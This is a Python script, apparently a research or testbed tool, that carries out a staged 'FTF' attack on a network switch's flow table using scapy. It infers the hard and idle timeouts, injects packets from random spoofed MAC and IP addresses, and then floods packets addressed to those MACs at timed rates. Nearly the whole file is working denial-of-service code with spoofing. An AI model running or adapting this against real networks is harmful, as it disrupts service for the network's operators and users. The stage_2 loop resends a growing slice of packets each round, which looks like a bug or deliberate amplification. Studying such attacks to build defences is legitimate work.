#!/usr/bin/env python3
import os
import sys
import json
import argparse
import random
import csv
from time import time, sleep
from scapy.all import sendp

from ftf_utils import FTFUtils

rng = random.Random(37)

def log_stage(path, stage, name, t0, t1, detail=""):
    new = not os.path.exists(path)
    with open(path, "a", newline="") as f:
        w = csv.writer(f)
        if new:
            w.writerow(["stage", "name", "ts_start", "ts_end", "duration_s", "detail"])
        w.writerow([stage, name, round(t0, 3), round(t1, 3), round(t1 - t0, 2), detail])

def stage_0(dst_ip, n, t_max, idle_timeout):
    hard_timeout = FTFUtils.estimate_hard_timeout(dst_ip, n, t_max)
    print(f"[*] T_hard={hard_timeout}", flush=True)
    sleep(hard_timeout)
    af = FTFUtils.estimate_idle_timeout(dst_ip, n, hard_timeout, idle_timeout)
    print(f"[*] T_idle={af}", flush=True)
    return hard_timeout, af

def stage_1(iface, npacket, added_new_macs, attack_frequency, local_ip: bool=False):
    packets = []
    macs = []
    for _ in range(npacket):
        src_mac = FTFUtils.random_mac()
        src_ip = FTFUtils.random_ip() if not local_ip else FTFUtils.random_local_ip()
        packet = FTFUtils.build_packet(src_mac, src_ip, "ff:ff:ff:ff:ff:ff", "10.0.0.255")
        macs.append(src_mac)
        packets.append(packet)

    i = 0
    n_pkts = len(packets)
    while i < n_pkts:
        j = FTFUtils.random_anp(added_new_macs)
        sendp(packets[i:i + j], iface=iface, verbose=False)
        sleep(FTFUtils.random_af(attack_frequency))
        i += j
        print(f"Packets {i}/{n_pkts}", flush=True)
    return macs

def stage_2(iface, npacket, added_new_packets, attack_frequency, macs, local_ip: bool=False):
    local_pool = macs.copy()
    rng.shuffle(local_pool)
    packets = []
    for i in range(npacket):
        src_mac = FTFUtils.random_mac()
        src_ip = FTFUtils.random_ip() if not local_ip else FTFUtils.random_local_ip()
        dst_mac = local_pool[i % len(local_pool)]
        dst_ip = FTFUtils.random_ip() if not local_ip else FTFUtils.random_local_ip()
        packets.append(FTFUtils.build_packet(src_mac, src_ip, dst_mac, dst_ip))

    i = 0
    n_pkts = len(packets)
    while i < n_pkts:
        j = FTFUtils.random_anp(added_new_packets)
        sendp(packets[0:i + j], iface=iface, verbose=False)
        sleep(FTFUtils.random_af(attack_frequency))
        i += j
        print(f"Packets {i}/{n_pkts}", flush=True)

def main():
    parser = argparse.ArgumentParser()
    parser.add_argument('--iface', required=True)
    parser.add_argument('--dst-ip', required=True, help="Destination IP per stage 0")
    parser.add_argument('--npacket', type=int, required=True)
    parser.add_argument('--anp', type=int, required=True)
    parser.add_argument('--anm', type=int, required=True)
    parser.add_argument('--n', type=int)
    parser.add_argument('--t-max', type=int)
    parser.add_argument('--out-file', type=str, default="/tmp/ftf.csv")
    parser.add_argument('--local-ip', action='store_true', help="Spoofed IP address in range 10.0.0.X")
    args = parser.parse_args()

    print(f"# [STAGE 0] T_idle Inference, timestamp {int(time())}", flush=True)
    t0 = time()
    hard_timeout, idle_timeout = 10, 5 # sim timeout estimation 
    hard_timeout, attack_frequency = stage_0(args.dst_ip, args.n, hard_timeout, idle_timeout)
    log_stage(args.out_file, 0, "timeout_inference", t0, time(),
            f"hard={hard_timeout};idle={attack_frequency}")

    not_exists = not os.path.exists(args.out_file)
    with open(args.out_file, "a+", newline="") as f:
        writer = csv.writer(f)
        if not_exists:
            writer.writerow(["npacket", "estimated_hard_timeout", "estimated_idle_timeout"])
        writer.writerow([args.npacket, hard_timeout, attack_frequency])
    
    print(f"# [STAGE 1] MAC Presenting, timestamp {int(time())}", flush=True)
    t0 = time()
    macs = stage_1(args.iface, args.npacket, args.anm, attack_frequency, args.local_ip)
    log_stage(args.out_file, 1, "mac_presenting", t0, time(),
            f"npacket={args.npacket};anm={args.anm}")

    print(f"# [STAGE 2] Flooding, timestamp {int(time())}", flush=True)
    t0 = time()
    stage_2(args.iface, args.npacket, args.anp, attack_frequency, macs, args.local_ip)
    log_stage(args.out_file, 2, "flooding", t0, time(),
            f"npacket={args.npacket};anp={args.anp}")

    print(f"[+] FTF attack completed, timestamp {int(time())}", flush=True)
    
if __name__ == '__main__':
    main()